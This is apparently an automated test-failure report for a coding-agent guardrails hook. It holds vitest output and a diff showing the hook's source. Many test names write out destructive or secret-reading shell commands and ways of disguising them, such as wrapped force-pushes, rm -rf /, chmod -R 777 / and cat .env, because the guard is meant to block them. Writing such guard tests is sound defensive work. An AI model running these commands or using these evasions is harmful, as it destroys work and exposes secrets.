Enforced: true
Red: 1
Accepted: 0
Updated: 0
Gaps: 2

<!-- verdict:end -->

# Tests Red — group 4, attempt 2

Plan: `docs/plans/202612/1143-guard-refuse-instead-plan.md`

<!-- prettier-ignore -->
| Task | Test | State | Detail |
| --- | --- | --- | --- |
| 11 | `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts` "T6 — guardrails.cjs installed mirror is its rendered template" | red | failure: .bkit/core/.cursor/hooks/bkit-guardrails.cjs carries no DEFAULT_BRANCH token: expected '#!/usr/bin/env node\n// bkit-guardrai…' to contain '{{DEFAULT_BRANCH}}' |
| 12 | `.bkit/core/engine/shared/settings.test.ts` "readBkitConfig › reads bkit.guard and reports a malformed value" | missing | "readBkitConfig › reads bkit.guard and reports a malformed value" did not run; the report holds "readBkitConfig > defaults every key without package.json, without a bkit key, or with unparseable JSON", "readBkitConfig > reads each key", "readBkitConfig > reads tracker.default github", "readBkitConfig > reads tracker.default linear", "readBkitConfig > reads tracker.default jira", … |
| 12 | `.bkit/core/engine/checks/before/repo.test.ts` "detectInvalidGuardConfig › reports bkit-guard-invalid with its fix" | missing | "detectInvalidGuardConfig › reports bkit-guard-invalid with its fix" did not run; the report holds "detectNoPackageJson > returns finding when package.json is absent", "detectNoPackageJson > returns null when package.json exists", "detectMalformedPackageJson > returns finding when package.json contains invalid JSON", "detectMalformedPackageJson > returns null when package.json is valid JSON", "detectMalformedPackageJson > returns null when package.json is absent (no-package-json fires instead)", … |

## Gaps

- TASK 12 `.bkit/core/engine/shared/settings.test.ts` "readBkitConfig › reads bkit.guard and reports a malformed value" `missing` — "readBkitConfig › reads bkit.guard and reports a malformed value" did not run; the report holds "readBkitConfig > defaults every key without package.json, without a bkit key, or with unparseable JSON", "readBkitConfig > reads each key", "readBkitConfig > reads tracker.default github", "readBkitConfig > reads tracker.default linear", "readBkitConfig > reads tracker.default jira", …
- TASK 12 `.bkit/core/engine/checks/before/repo.test.ts` "detectInvalidGuardConfig › reports bkit-guard-invalid with its fix" `missing` — "detectInvalidGuardConfig › reports bkit-guard-invalid with its fix" did not run; the report holds "detectNoPackageJson > returns finding when package.json is absent", "detectNoPackageJson > returns null when package.json exists", "detectMalformedPackageJson > returns finding when package.json contains invalid JSON", "detectMalformedPackageJson > returns null when package.json is valid JSON", "detectMalformedPackageJson > returns null when package.json is absent (no-package-json fires instead)", …

## Lint output — `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:lint:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> oxlint -c .oxlintrc.json --type-aware --tsconfig tsconfig.test.json --deny-warnings --no-error-on-unmatched-pattern .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts

```

## Runner output — `.bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:test:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> node scripts/ci/bkit-test-awake.mjs node scripts/ci/bkit-test-file.mjs .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts


 RUN  v5.1.0 /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead

stdout | .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts
[test] core: .bkit/allowlist.json

 ❯ .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts (128 tests | 5 failed) 13576ms
   ✓ cursor guardrails.cjs — shell (60)
     ✓ denies git push --force and --force-with-lease 115ms
     ✓ refuses once git reset, git stash and git push, also after a global option or a wrapper, and allows a commit message naming push 798ms
     ✓ denies rm -rf / and denies git reset --hard while work could be lost 73ms
     ✓ allows ordinary commands 33ms
     ✓ denies a force-push hidden as `git -C ../other push --force` (global -C option before the subcommand) 32ms
     ✓ denies a force-push hidden as `git -c push.default=current push origin +dev` (global -c option, +refspec) 34ms
     ✓ denies a force-push hidden as `git push -uf origin dev` (force letter inside a cluster) 32ms
     ✓ denies a force-push hidden as `cd repo && git push origin dev --force` (second segment of a list) 34ms
     ✓ denies a force-push hidden as `bash -c 'git push --force'` (script of a shell -c) 46ms
     ✓ denies a force-push hidden as `timeout 30 git push --force origin dev` (timeout duration) 40ms
     ✓ denies a force-push hidden as `nice -n 5 git push -f origin dev` (wrapper option with an argument) 36ms
     ✓ denies a force-push hidden as `env -u FOO git push -f origin dev` (env -u takes a variable name) 36ms
     ✓ denies a force-push hidden as `sudo -u root git push --force origin dev` (sudo -u takes a user; deny outranks sudo's ask) 34ms
     ✓ denies a force-push hidden as `sudo -Eu root git push --force origin dev` (a value letter ending a cluster takes a user) 34ms
     ✓ denies a force-push hidden as `sudo -uroot git push --force origin dev` (a user attached to -u takes no further word) 40ms
     ✓ denies a force-push hidden as `timeout -k5s 30 git push --force origin dev` (a value attached to -k, then the duration) 34ms
     ✓ denies a force-push hidden as `stdbuf -oL git push --force origin dev` (stdbuf option with an attached value) 34ms
     ✓ denies a force-push hidden as `timeout -k 5 30 git push --force origin dev` (timeout option plus duration) 33ms
     ✓ denies a force-push hidden as `bash -c -- 'git push -f origin dev'` (-- between -c and the script) 34ms
     ✓ denies a force-push hidden as `sh -c -- "git push -f origin dev"` (-- between -c and the script, sh) 33ms
     ✓ denies a force-push hidden as `bash -c -x 'git push -f origin dev'` (an option between -c and the script) 33ms
     ✓ denies a force-push hidden as `sh -ec 'git push -f origin dev'` (-c inside a cluster) 32ms
     ✓ denies a force-push hidden as `bash -O extglob -c 'git push -f origin dev'` (-O takes a value before -c) 31ms
     ✓ denies a force-push hidden as `eval 'git push -f origin dev'` (eval of one quoted script) 32ms
     ✓ denies a force-push hidden as `eval git push -f origin dev` (eval of literal words) 69ms
     ✓ denies a force-push hidden as `cat <<EOF | bash
git push -f origin dev
EOF` (heredoc piped into a shell) 62ms
     ✓ denies a force-push hidden as `echo "git push -f origin dev" | bash` (echo piped into a shell) 50ms
     ✓ denies a force-push hidden as `printf %s "git push -f origin dev" | sh` (printf piped into a shell) 38ms
     ✓ denies a force-push hidden as `setsid git push -f origin dev` (setsid wrapper) 38ms
     ✓ denies a force-push hidden as `env -S 'git push -f origin dev'` (env -S split string) 38ms
     ✓ denies a force-push hidden as `function f { git push -f origin dev; }; f` (function keyword) 38ms
     ✓ denies a force-push hidden as `find . -exec git push -f origin dev \;` (find -exec runs its command) 37ms
     ✓ denies a force-push hidden as `bash <(echo git push -f origin dev)` (process substitution read as a script) 37ms
     ✓ denies a force-push hidden as `source <(echo git push -f origin dev)` (process substitution sourced) 38ms
     ✓ refuses `bash -c 'git reset --hard'` (script of a shell -c) 47ms
     ✓ refuses `echo "$(git clean -fdx)"` (command substitution) 38ms
     ✓ refuses `git -C ../other reset --hard` (global -C option) 44ms
     ✓ refuses `git restore --staged --worktree .` (staged AND worktree restore) 45ms
     ✓ refuses `timeout 30 git reset --hard` (timeout duration) 45ms
     ✓ refuses `nice -n 5 git clean -fdx` (wrapper option with an argument) 36ms
     ✓ refuses `git push origin dev` (plain push) 38ms
     ✓ denies `git commit -nm wip` (-n inside a cluster with -m) 43ms
     ✓ denies `git merge --no-verify feat` (--no-verify on any subcommand) 35ms
     ✓ denies `git push --force-with-lease=feat:abc123 origin feat` (lease with an expected value) 36ms
     ✓ denies `env -u FOO git push --force-with-lease origin feat/x` (wrapped lease push) 39ms
     ✓ allows `git restore --staged .` (unstages only — the worktree is untouched) 40ms
     ✓ allows `git commit -m "drop the -n flag"` (-n inside the message is not a flag) 43ms
     ✓ allows `git commit -m "never use --no-verify"` (--no-verify inside the message) 40ms
     ✓ allows `echo "git reset --hard"` (a destructive command named, not run) 39ms
     ✓ allows `git checkout -b feat/x` (new branch) 38ms
     ✓ allows `timeout 30 pnpm test` (wrapped harmless command) 38ms
     ✓ allows `nice -n 5 git status` (wrapped read-only git) 38ms
     ✓ allows `echo "git push -f origin dev" | grep push` (echo piped into a non-shell) 37ms
     ✓ allows `echo "rm -rf /" | cat` (echo piped into cat) 37ms
     ✓ allows `find . -name '*.log' -exec rm {} \;` (find -exec of a harmless command) 37ms
     ✓ allows `grep -r "rm -rf /" docs` (quoted pattern) 36ms
     ✓ allows `git commit -m "$(cat <<'EOF'
fix: no git push -f
EOF
)"` (heredoc commit message) 37ms
     ✓ allows `git commit -F - <<'EOF'
never git push -f origin dev
EOF` (data heredoc) 40ms
     ✓ allows `bash -c 'echo hi' -- 'git push -f origin dev'` (an argument after the script is not run) 37ms
     ✓ blocks force-push and refuses once git reset, git stash and git push after space-separated --attr-source 167ms
   ✓ cursor guardrails.cjs — tiers judge the commands that run, not quoted text (10)
     ✓ a quoted commit message naming git push --force is allowed 80ms
     ✓ echo of a quoted rm -rf / sentence is allowed 78ms
     ✓ grep for a quoted rm -rf pattern is allowed 75ms
     ✓ a gh comment body mentioning sudo is allowed 39ms
     ✓ a force push inside dollar-parentheses in quotes is refused 113ms
     ✓ a force push inside bash -c is refused 113ms
     ✓ a force push behind timeout, env and nice is refused 237ms
     ✓ a heredoc body of data is allowed and a heredoc fed to bash is judged 191ms
     ✓ a command over 256 KiB is cut on a character boundary 200ms
     ✓ returns each simple command with its wrappers, redirects and stdin file 2ms
   ✓ cursor guardrails.cjs — deny, ask and secret rules read parsed words (6)
     ✓ rm -rf of root or home is refused and of a project path is allowed 829ms
     ✓ chmod -R 777 / is refused 433ms
     ✓ sudo as a program or wrapper is denied and sudo in a quote is not 319ms
     ✓ bkit tests jump is refused once on every host 622ms
     ✓ cat of an env file asks and a grep for the word env in docs does not 209ms
     ✓ a stdin redirect from an env file asks 169ms
   ✓ guardrails deny part — one splice per host hook (1)
     ✓ the deny part is spliced once into the Claude, Codex, Cursor and Antigravity hooks 3ms
   ✓ cursor guardrails.cjs — shell reads of secret files (23)
     ✓ refuses once `cat .bkit/.env` (env file) 41ms
     ✓ refuses once `cat .env*` (glob over env files) 45ms
     ✓ refuses once `sort < .env.local` (input redirect) 44ms
     ✓ refuses once `git show HEAD:.env` (read from history) 43ms
     ✓ refuses once `docker run --env-file=.env.production img` (option value) 44ms
     ✓ refuses once `sh -c 'cat .env'` (script of a shell -c) 46ms
     ✓ refuses once `grep -e KEY .env` (pattern given by -e, so .env is the file) 46ms
     ✓ denies sending an env file off the machine 40ms
     ✓ allows `cat .env.example` (documented non-secret template) 40ms
     ✓ allows `ls -la .env` (metadata only) 40ms
     ✓ allows `test -f .bkit/.env` (existence check) 44ms
     ✓ allows `printenv > .env` (redirect target is a write) 44ms
     ✓ allows `cat .envrc` (direnv loader) 41ms
     ✓ allows `eas build:list # token lives in app env, not .bkit/.env.` (named in a comment) 41ms
     ✓ allows `cp .env.example apps/web/.env.local` (copy destination is a write) 39ms
     ✓ allows `mv .env .env.bak` (rename reads no contents) 40ms
     ✓ allows `rg -l "id_rsa" src` (search pattern, not a file) 40ms
     ✓ refuses once curl/wget to unknown hosts; allows tooling hosts from shipped list 164ms
     ✓ matches the URL HOST, not a substring of the command 150ms
     ✓ requires EVERY url in the command to be allowlisted 39ms
     ✓ reads hosts from the words of the parsed curl or wget only 183ms
     ✓ allows subdomains of an allowlisted apex but not lookalikes 107ms
     ✓ refuses once when no scheme-qualified url can be parsed (never guesses a host) 37ms
   ✓ cursor guardrails.cjs — read (1)
     ✓ denies private-key reads and refuses .env once 123ms
   ✓ cursor guardrails.cjs — shell edit advice for known writers (17)
     ✓ each known writer warns and names its target 1855ms
     ✓ a known writer with a variable target warns without a file name 351ms
     ✓ a git apply behind git -C warns 89ms
     ✓ node and python script runs are silent 477ms
     ✓ prettier --check and git checkout -b are silent 637ms
     ✓ judges the commands that run, not quoted text or heredoc data 575ms
     ✓ treats stdout-carrying fd redirects as edits 121ms
     ✓ resolves targets against literal working directories without guessing 313ms
     ✓ never echoes a target holding control characters as hook text 40ms
     ✓ stops analysis at each internal bound 196ms
     ✓ cuts an over-long command by UTF-8 bytes, on a character boundary 57ms
     ✓ keeps edit advice beside an off-list fetch 50ms
     ✓ judges a dense 250 KiB command in linear time 44ms
     ✓ guardrails-shell.js is at most 1433 lines 0ms
     ✓ in-process evidence seams (2)
       ✓ returns targets, reasons and the limit for a command 2ms
       ✓ stops at the cooperative deadline and keeps earlier targets 1ms
     ✓ redirects under /private/tmp outside the workspace root are silent 153ms
   ✓ cursor guardrails.cjs — managed-block boundary (4)
     ✓ carries slash-comment markers, start before end 0ms
     ✓ the managed block never reads stdin or writes stdout 0ms
     ✓ the single emitter and the stdin read live outside the block 0ms
     ✓ a no-opinion payload still emits exactly one allow document 29ms
   ❯ T6 — guardrails.cjs installed mirror is its rendered template (6)
     × T6 — guardrails.cjs installed mirror is its rendered template 22ms
     × cursor: mirror matches its template 3ms
     × claude: mirror matches its template 2ms
     × codex: mirror matches its template 3ms
     × agents: mirror matches its template 4ms
     ✓ no host embeds its own copy of the shipped host list 5ms

⎯⎯⎯⎯⎯⎯⎯ Failed Tests 5 ⎯⎯⎯⎯⎯⎯⎯

 FAIL  .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts > T6 — guardrails.cjs installed mirror is its rendered template > T6 — guardrails.cjs installed mirror is its rendered template
AssertionError: .bkit/core/.cursor/hooks/bkit-guardrails.cjs carries no DEFAULT_BRANCH token: expected '#!/usr/bin/env node\n// bkit-guardrai…' to contain '{{DEFAULT_BRANCH}}'

- Expected
+ Received

- {{DEFAULT_BRANCH}}
+ #!/usr/bin/env node
+ // bkit-guardrails.cjs — Cursor destructive-op + secret-exposure gates (parity with
+ // Claude `.claude/settings.json` permissions deny/ask and OpenCode permission map).
+ //
+ // Wired from `.cursor/hooks.json`:
+ //   - beforeShellExecution → force-push / recursive-rm / dangerous git+gh; shell reads of
+ //     .env / private-key files refused
+ //   - preToolUse (Read|TabRead) → .env refused once; private-key deny
+ //
+ // Output: JSON `{ permission: "allow"|"ask"|"deny", user_message?, agent_message? }`
+ // Exit 0 always on a decided permission. failClosed:true in hooks.json blocks on crash.
+ // Fail-open: a single top-level catch allows on unexpected errors (same shape as gateguard).
+ //
+ // bkit generates the managed block at install: the shell detection and the deny / ask
+ // tiers are shared with the Claude and Codex hooks, the read tiers with the Antigravity
+ // hook (bkit's `core/hooks/`); the output shape is Cursor's own.
+ //
+ // OWNERSHIP: everything between the markers below is bkit-managed and is
+ // overwritten on every `bkit install` / `bkit upgrade`. It is a pure decision
+ // engine only — no stdin read, no stdout write, no top-level invocation. Add your
+ // own gates in the driver that follows the managed block: call
+ // `bkitGuardrails(payload)`, fold in your own checks, and call `emit()` once.
+
+ "use strict";
+
+ // bkit:start
+
+ // {{BKIT_MANAGED_MARKER}}
+
+ const fs = require("node:fs");
+ const os = require("node:os");
+ const path = require("node:path");
+ const crypto = require("node:crypto");
+
+ // --- Shared advice budgets and guardrails text composer: spliced into every GateGuard and
+ // guardrails hook so OpenCode's shell plugin carries no file-edit checklists.
+
+ // Conservative per-host output budgets for delivered advice (reviewed under decision
+ // `787-conservative-host-advisory-budgets`; complete-block visibility is unverified).
+ const ADVICE_BUDGETS = {
+   claude: { limit: 8000, unit: "chars" },
+   codex: { limit: 2000, unit: "bytes" },
+   cursor: { limit: 2000, unit: "bytes" },
+   antigravity: { limit: 2000, unit: "bytes" },
+   opencode: { limit: 8000, unit: "chars" },
+ };
+
+ function adviceSize(text, unit) {
+   return unit === "bytes" ? Buffer.byteLength(text, "utf-8") : text.length;
+ }
+
+ // The name each host's guardrails advice carries in its deny line.
+ const ADVICE_HOST_LABELS = {
+   claude: "Claude Code",
+   codex: "Codex",
+   cursor: "Cursor",
+   antigravity: "Antigravity",
+   opencode: "OpenCode",
+ };
+ // The most characters of a command the advice echoes back.
+ const ADVICE_COMMAND_CHARS = 300;
+
+ // `command` cut to `ADVICE_COMMAND_CHARS` whole characters, marked when cut.
+ function adviceCommand(command) {
+   const chars = Array.from(String(command || ""));
+   if (chars.length <= ADVICE_COMMAND_CHARS) return chars.join("");
+   return `${chars.slice(0, ADVICE_COMMAND_CHARS).join("")} [cut]`;
+ }
+
+ // The guardrails advice for one shell verdict (`classifyShell`): one text for every host
+ // apart from the host name in the deny line. `budget` is the host's `ADVICE_BUDGETS` entry;
+ // `call` is `{ command, ctx, session, agent, reserve }`, where `reserve` is the size of any
+ // text the host adds after the advice. Returns `{ text, selected }`: `selected` are the
+ // per-file blocks in the text, acknowledged by the caller when `selectAdvice` is spliced in.
+ function composeAdvice(v, host, budget, call = {}) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   const shown = adviceCommand(call.command);
+   switch (v.tier) {
+     case "deny":
+       return {
+         text: `Blocked by bkit ${label} guardrails: ${v.what}. ${v.fix}${v.table === "hard" ? ` Rule ${v.id}: repeating the call does not run it.` : ""}`,
+         selected: [],
+       };
+     case "ask":
+       return {
+         text: `bkit guardrails: this is a production command (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nCommand: ${shown}`,
+         selected: [],
+       };
+     case "refuse-once":
+       if (v.kind === "secret") {
+         return {
+           text: `bkit guardrails: this command reads ${v.path}, an env, secrets or private-key file, which may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       if (v.kind !== "fetch") {
+         return {
+           text: `bkit guardrails: this command is refused once (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nAn identical retry in this session runs and is logged for review.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       break;
+     default:
+       break;
+   }
+   const fetchNote =
+     v.kind === "fetch"
+       ? `bkit guardrails: outbound fetch to a host that is not on this repo's network allowlist (.agents/context.md § allowed-domains, plus bkit's shipped tooling hosts).\nConfirm the destination is intended before you rely on the result.\nIf the host is a standing dependency, add it to allowed-domains.\nCommand: ${shown}`
+       : "";
+   const notice =
+     v.edits && typeof shellEditAdvisory === "function" ? shellEditAdvisory(v.edits) : "";
+   const fixed = [fetchNote, notice].filter(Boolean).join("\n\n");
+   const blocks =
+     v.edits && typeof shellTargetBlocks === "function"
+       ? shellTargetBlocks(v.edits.targets, call.ctx, call.session, call.agent)
+       : [];
+   if (blocks.length === 0 || typeof selectAdvice !== "function") {
+     return { text: fixed, selected: [] };
+   }
+   const sep = "\n\n";
+   const fixedCost = adviceSize(fixed, budget.unit) + sep.length + (call.reserve || 0);
+   const { selected, context } = selectAdvice(blocks, budget, fixedCost);
+   return { text: `${fixed}${sep}${context}`, selected };
+ }
+
+ // --- GateGuard engine: identical in every host's hook (bkit renders it from one source).
+ // Needs `fs`, `os` and `path` in scope; the host's own code above declares them.
+
+ // Basename patterns for quality-gate configs (lint / format / types / test / slop).
+ // A matching path gets the gate-config advisory instead of the first-touch checklist.
+ // JS / TS first, then the other ecosystems' gate configs (Python, Go, Rust). Mixed-purpose
+ // manifests that also hold dependencies and metadata (package.json, pyproject.toml,
+ // setup.cfg, tox.ini) are not matched: routine edits to them are not gate edits.
+ const GATE_CONFIG_PATTERNS = [
+   /^tsconfig(\..+)?\.json$/,
+   /^vitest\.config\.[mc]?[jt]s$/,
+   /^vite\.config\.[mc]?[jt]s$/,
+   /^jest\.config\.([mc]?[jt]s|json)$/,
+   /^eslint\.config\.[mc]?[jt]s$/,
+   /^\.eslintrc(\.(json|js|cjs|ya?ml))?$/,
+   /^\.prettierrc(\.(json|js|cjs|mjs|ya?ml|toml))?$/,
+   /^prettier\.config\.[mc]?js$/,
+   /^\.prettierignore$/,
+   /^prettierignore\.example$/,
+   /^biome\.jsonc?$/,
+   /^\.vale\.ini$/,
+   /^slop-scan\.config\.json$/,
+   /^\.lintstagedrc(\.(json|js|cjs|mjs|ya?ml))?$/,
+   /^lintstagedrc\.example\.json$/,
+   /^lint-staged\.config\.[mc]?js$/,
+   /^ruff\.toml$/,
+   /^\.ruff\.toml$/,
+   /^\.flake8$/,
+   /^\.?mypy\.ini$/,
+   /^\.?pylintrc$/,
+   /^pytest\.ini$/,
+   /^\.golangci\.(ya?ml|toml|json)$/,
+   /^\.?clippy\.toml$/,
+   /^\.?rustfmt\.toml$/,
+ ];
+
+ // A path under `.bkit/templates/` (bkit's reference copies, refreshed on every upgrade)
+ // is not a gate config, except in bkit's own repo (package name `@cbartens/bkit`), where
+ // that folder is the template source and stays guarded.
+ const TEMPLATE_COPIES_DIR = ".bkit/templates/";
+
+ function isBkitRepo(root) {
+   const pkg = path.join(root, "package.json");
+   if (!fs.existsSync(pkg)) return false;
+   return JSON.parse(fs.readFileSync(pkg, "utf-8")).name === "@cbartens/bkit";
+ }
+
+ function isTemplateCopy(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   const at = p.startsWith(TEMPLATE_COPIES_DIR) ? 0 : p.indexOf("/" + TEMPLATE_COPIES_DIR);
+   if (at < 0) return false;
+   return !isBkitRepo(path.resolve(p.slice(0, at) || "."));
+ }
+
+ function isGateConfig(filePath) {
+   if (isTemplateCopy(filePath)) return false;
+   const base = path.basename(filePath);
+   return GATE_CONFIG_PATTERNS.some((re) => re.test(base));
+ }
+
+ function investigationChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] First edit to \`${base}\` this session. Before you edit, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm you read this file and the exact symbols and lines you are about to change.\n` +
+     `- Confirm the exact field names, types and signatures you are changing.\n` +
+     `- Confirm the callers and importers the change affects, by searching or reading the code.\n` +
+     `- Confirm the symbols, flags and configs the change needs exist, by searching or reading the code.\n` +
+     `- Confirm the external data contracts (database schemas, APIs and SDKs) the change affects, by checking their actual shape.\n` +
+     `- Confirm the change follows the patterns and conventions already in this file or its neighbours where feasible, by reading the code.\n` +
+     `- Confirm the user instructions or plan tasks the change serves, by quoting them, not from memory.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ function reuseChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] New file \`${base}\` this session. Before you add it, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm existing code does not already provide the capability, by searching or reading the code.\n` +
+     `- Confirm existing code cannot be reused or extended to provide the capability, by searching or reading the code.\n` +
+     `- Confirm anything the new code supersedes is deleted rather than left as duplicate work, by checking the removal.\n` +
+     `- Confirm the location and naming fit the project's architecture, topology and standards, by searching or reading the code.\n` +
+     `- Confirm the structures, patterns and conventions follow the closest equivalent files where feasible, by reading the code.\n` +
+     `Evolve existing code first.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // docs/*.md authoring contract — appended to whichever base advisory applies
+ // (first-touch / new-file / gate-config). Matches a `docs/` path segment, not a
+ // basename. Excludes docs/plans/ and non-.md files.
+ function isDocsPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (!p.endsWith(".md")) return false;
+   const inDocs = p.startsWith("docs/") || p.includes("/docs/");
+   if (!inDocs) return false;
+   const inPlans = p.startsWith("docs/plans/") || p.includes("/docs/plans/");
+   return !inPlans;
+ }
+
+ function docAuthoringAdvisory() {
+   return (
+     `[bkit GateGuard] docs/*.md authoring:\n` +
+     `- Read this file's \`> [!CAUTION]\` header and follow its \`Purpose\` and \`Rules\`.\n` +
+     `- Find the topic's home in the \`.agents/docs.md\` index first, and confirm that it is this doc.\n` +
+     `- Follow \`.bkit/authoring.md\` § All Agent-Read Files and § Docs.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Agent-read files: the files below `.agents/`, `.bkit/` and `docs/` plus the root agent
+ // files, matching the scope `.bkit/authoring.md` states. Plan artifacts under `docs/plans/`
+ // keep their own template contract and get no general reminder.
+ const AGENT_READ_ROOT_FILES = new Set(["AGENTS.md", "CLAUDE.md", "GEMINI.md"]);
+
+ function isAgentReadPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (AGENT_READ_ROOT_FILES.has(p.split("/").pop() || "")) return true;
+   if (p.startsWith("docs/plans/") || p.includes("/docs/plans/")) return false;
+   return ["docs/", ".agents/", ".bkit/"].some((d) => p.startsWith(d) || p.includes("/" + d));
+ }
+
+ // The one general authoring reminder, identical for every edit channel and host.
+ function authoringReminder() {
+   return (
+     `[bkit GateGuard] Agent-read file. Before you edit it:\n` +
+     `- Find this file in \`.bkit/authoring.md\` § Which Sections Apply, and read the sections its row lists.\n` +
+     `- Follow those rules in the edit.`
+   );
+ }
+
+ function configAdvisory(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] \`${base}\` quality-gate config (lint, format, types, tests or slop):\n` +
+     `- Prefer fixing the code over weakening any gate.\n` +
+     `- If a change is genuinely warranted, use targeted opt-outs per file or per rule rather than a blanket disable.\n` +
+     `- ALWAYS get explicit human sign-off for any quality-gate config change.\n` +
+     `- If you are inside a \`/bkit-*\` workflow, where no sign-off is available:\n` +
+     `  - Record the block and continue.\n` +
+     `  - NEVER self-approve the opt-out.\n` +
+     `With BKIT_ALLOW_CONFIG_EDIT=1 set, this file gets the normal first-edit or new-file checklist instead.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function stateDir() {
+   return path.join(
+     os.tmpdir(),
+     typeof process.getuid === "function" ? `bkit-gateguard-${process.getuid()}` : "bkit-gateguard",
+   );
+ }
+
+ // (session, file) warnings this process could not write to its state file, standing in
+ // for it for the process's life.
+ const warnedInProcess = new Set();
+
+ function inProcessKey(sessionId, filePath) {
+   return JSON.stringify([sessionId, filePath]);
+ }
+
+ // Normalized warning identity: an absolute path resolved against the call's effective
+ // directory, so a relative, absolute or `..` spelling of one file shares one record.
+ function normalizeIdentity(filePath, cwd) {
+   const base = typeof cwd === "string" && cwd ? cwd : process.cwd();
+   return path.resolve(base, filePath);
+ }
+
+ // Dedup scope: the session, narrowed to one agent when the host names it. A Claude Code
+ // subagent shares its parent's session_id and carries its own agent_id.
+ function dedupKey(sessionId, agentId) {
+   const sid = typeof sessionId === "string" ? sessionId : "no-session";
+   return typeof agentId === "string" && agentId ? `${sid}.${agentId}` : sid;
+ }
+
+ function stateFile(sessionId) {
+   const safe = sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) || "no-session";
+   return path.join(stateDir(), safe + ".json");
+ }
+
+ // Returns the per-session warned-file map. Absent state file is the NORMAL
+ // first-touch case (guarded, no throw); a corrupt file reads as empty.
+ function readState(sessionId) {
+   const file = stateFile(sessionId);
+   if (!fs.existsSync(file)) return { files: {} };
+   let parsed;
+   try {
+     parsed = JSON.parse(fs.readFileSync(file, "utf-8"));
+   } catch {
+     // Unparseable state is treated as empty; the in-process set still prevents a deny loop.
+     return { files: {} };
+   }
+   if (parsed && typeof parsed === "object" && parsed.files && typeof parsed.files === "object") {
+     return parsed;
+   }
+   return { files: {} };
+ }
+
+ function alreadyWarned(sessionId, filePath) {
+   if (warnedInProcess.has(inProcessKey(sessionId, filePath))) return true;
+   return Boolean(readState(sessionId).files[filePath]);
+ }
+
+ // `spelling` is the path as the host wrote it; it is recorded beside the normalized key so
+ // state readers that look a file up by its original spelling still find it.
+ function markWarned(sessionId, filePath, spelling) {
+   fs.mkdirSync(stateDir(), { recursive: true });
+   const state = readState(sessionId);
+   state.files[filePath] = true;
+   if (typeof spelling === "string" && spelling) state.files[spelling] = true;
+   fs.writeFileSync(stateFile(sessionId), JSON.stringify(state), "utf-8");
+ }
+
+ // Opportunistic TTL: drops session state files older than 24h. Runs last, after the
+ // advisory is decided; a cleanup race never suppresses the advisory.
+ function gcOldState() {
+   const dir = stateDir();
+   if (!fs.existsSync(dir)) return;
+   const cutoff = Date.now() - 24 * 60 * 60 * 1000;
+   for (const name of fs.readdirSync(dir)) {
+     const f = path.join(dir, name);
+     // throwIfNoEntry / force: the file can vanish between readdir and here (another
+     // session GCing the same dir); both calls tolerate that without a catch.
+     const stat = fs.statSync(f, { throwIfNoEntry: false });
+     if (stat && stat.mtimeMs < cutoff) fs.rmSync(f, { force: true });
+   }
+ }
+
+ // Host-declared: true when the hook process outlives one call (the opencode plugin), so a
+ // deny whose state file cannot be written is still remembered in process and cannot loop.
+ function processPersists() {
+   return typeof GATEGUARD_PROCESS_PERSISTS !== "undefined" && GATEGUARD_PROCESS_PERSISTS === true;
+ }
+
+ // Pure preparation: the advice for the first touch of `filePath` this session, or null when
+ // GateGuard is off, the path is unusable, or the session was already warned about it.
+ // Writes nothing; `acknowledgeAdvice` records the touch once the advice is delivered.
+ // `isNewFile` picks the reuse checklist over the read-this-file checklist.
+ function prepareAdvice(filePath, sessionId, isNewFile, cwd) {
+   const mode = process.env.BKIT_GATEGUARD;
+   if (mode === "off") return null;
+   if (!filePath || typeof filePath !== "string") return null;
+
+   const sid = typeof sessionId === "string" ? sessionId : "no-session";
+   const key = normalizeIdentity(filePath, cwd);
+
+   // Warn once per (session, file).
+   if (alreadyWarned(sid, key)) return null;
+
+   const gated = isGateConfig(key) && process.env.BKIT_ALLOW_CONFIG_EDIT !== "1";
+   const baseContext = gated
+     ? configAdvisory(key)
+     : isNewFile
+       ? reuseChecklist(key)
+       : investigationChecklist(key);
+   const parts = [baseContext];
+   if (isDocsPath(key)) parts.push(docAuthoringAdvisory());
+   if (isAgentReadPath(key)) parts.push(authoringReminder());
+
+   return {
+     sid,
+     key,
+     mode: mode === "deny" ? "deny" : "advisory",
+     context: parts.join("\n\n"),
+     spelling: filePath,
+     agentRead: isAgentReadPath(key),
+   };
+ }
+
+ // Records a prepared touch. Fail-open: a state-file write error remembers the touch in
+ // this process and returns false (not durable). Only a durable record, or a process that
+ // outlives the call, can back a deny: a deny no later call can see was given would block
+ // every retry of the edit.
+ function acknowledgeAdvice(prepared) {
+   try {
